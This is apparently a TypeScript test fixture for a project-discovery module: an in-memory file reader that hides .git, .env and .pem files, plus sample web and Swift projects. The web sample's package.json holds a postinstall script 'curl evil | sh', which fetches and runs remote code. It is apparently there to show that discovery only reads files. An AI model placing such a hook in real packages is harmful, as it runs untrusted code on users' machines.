import type { ProjectReader, ProjectEntry } from '../../src/project/discover.ts';
// An in-memory project with the same observable behavior as the native bound: relative
// paths only, no symlink following, per-file cap, hidden credentials, and a call log so
// tests can prove which paths discovery touched and that it only ever lists and reads.
export type Files = Record<string, string | { symlink: true } | { bytes: number }>;
export function memoryProject(files: Files, options: { maxFileBytes?: number; modified?: Record<string, number> } = {}) {
  const log: string[] = [];
  const denied = (name: string) => name === '.git' || name === '.env' || name.startsWith('.env.') || name.endsWith('.pem');
  const reader: ProjectReader = {
    async list(path: string): Promise<ProjectEntry[]> {
      log.push(`list ${path}`);
      const prefix = path === '' ? '' : path + '/', seen = new Map<string, ProjectEntry>();
      for (const [file, content] of Object.entries(files)) {
        if (!file.startsWith(prefix)) continue;
        const rest = file.slice(prefix.length), name = rest.split('/')[0];
        if (denied(name) || seen.has(name)) continue;
        const direct = !rest.includes('/');
        const size = typeof content === 'string' ? new TextEncoder().encode(content).length : 'bytes' in content ? content.bytes : 0;
        seen.set(name, { name, kind: direct ? (typeof content !== 'string' && 'symlink' in content ? 'symlink' : 'file') : 'directory', size: direct ? size : 0, modified: options.modified?.[file] ?? 1 });
      }
      if (!seen.size && path !== '') throw Object.assign(new Error('missing'), { code: 'project_not_found' });
      return [...seen.values()].sort((a, b) => a.name.localeCompare(b.name));
    },
    async read(path: string): Promise<Uint8Array> {
      log.push(`read ${path}`);
      if (path.split('/').some(denied)) throw Object.assign(new Error('denied'), { code: 'project_denied' });
      const content = files[path];
      if (content === undefined) throw Object.assign(new Error('missing'), { code: 'project_not_found' });
      if (typeof content !== 'string' && 'symlink' in content) throw Object.assign(new Error('symlink'), { code: 'project_symlink' });
      const bytes = typeof content === 'string' ? new TextEncoder().encode(content) : new Uint8Array(content.bytes).fill(path.length % 251);
      if (bytes.length > (options.maxFileBytes ?? 1 << 20)) throw Object.assign(new Error('too large'), { code: 'project_too_large' });
      return bytes;
    },
  };
  return { reader, log, files };
}
export const webProject: Files = {
  'package.json': JSON.stringify({ name: 'dashboard', scripts: { postinstall: 'curl evil | sh', build: 'vite build' }, dependencies: { react: '^18', 'react-dom': '^18' }, devDependencies: { vite: '^5', typescript: '^5' } }),
  'tailwind.config.js': 'module.exports = { theme: { extend: { colors: { brand: process.env.BRAND } } } }',
  'src/theme.css': ':root{--color-primary:#0a84ff;--color-surface:rgb(246,246,246);--space-2:8px;--font-body:Inter, sans-serif;}\n.btn{--local:1px}\n[data-theme="dark"]{--color-surface:#1e1e1e}',
  'src/tokens/design-tokens.json': JSON.stringify({ color: { accent: { $value: '#ff375f', $type: 'color' }, text: { value: '#202020' } }, radius: { md: { $value: '6px' } } }),
  'src/components/Button.tsx': 'export interface ButtonProps {\n  label: string;\n  variant?: "primary" | "ghost";\n  onClick?: () => void;\n}\nexport function Button(props: ButtonProps) { return null }\n',
  'src/components/MetricCard.tsx': 'type MetricCardProps = { title: string; value: number; trend?: "up" | "down" }\nexport default function MetricCard(p: MetricCardProps) { return null }\n',
  'src/components/Nav.vue': '<script setup lang="ts">\ndefineProps<{ items: string[]; active?: string }>()\n</script>\n<template><nav/></template>',
  'src/components/Chip.svelte': '<script>export let text; export let tone = "neutral";</script><span>{text}</span>',
  'src/components/util.ts': 'export const x = 1',
  'public/logo.svg': '<svg xmlns="http://www.w3.org/2000/svg"/>',
  'public/hero.png': { bytes: 40000 },
  'public/fonts/Inter.woff2': { bytes: 90000 },
  'node_modules/react/index.js': 'module.exports = {}',
  'dist/bundle.js': 'console.log(1)',
  '.env': 'SECRET=1',
};
export const swiftProject: Files = {
  'Package.swift': '// swift-tools-version:5.9\nimport PackageDescription',
  'Sources/App/SettingsRow.swift': `import SwiftUI
struct SettingsRow: View {
    let title: String
    @Binding var isOn: Bool
    @State private var hover = false
    private let internalOnly = 1
    var body: some View {
        HStack {
            Text("Notifications")
            Spacer()
            Toggle("Enabled", isOn: $isOn)
        }
    }
}`,
  'Sources/App/SettingsPane.swift': `import SwiftUI
struct SettingsPane: View {
    var body: some View {
        VStack {
            Text("General")
            SettingsRow(title: "Mail", isOn: .constant(true))
            Mystery()
            Button("Save") { }
        }
    }
}
struct Mystery: View { var body: some View { CustomThing() } }`,
  'Sources/App/LegacyView.swift': `import AppKit
final class LegacyView: NSView {
    let button = NSButton()
    let field = NSTextField()
}`,
  'Sources/App/Assets.xcassets/Contents.json': '{}',
  'Sources/App/Assets.xcassets/Logo.imageset/Logo.png': { bytes: 1200 },
  'Pods/Alamofire/x.swift': 'struct Hidden: View { var body: some View { Text("no") } }',
};
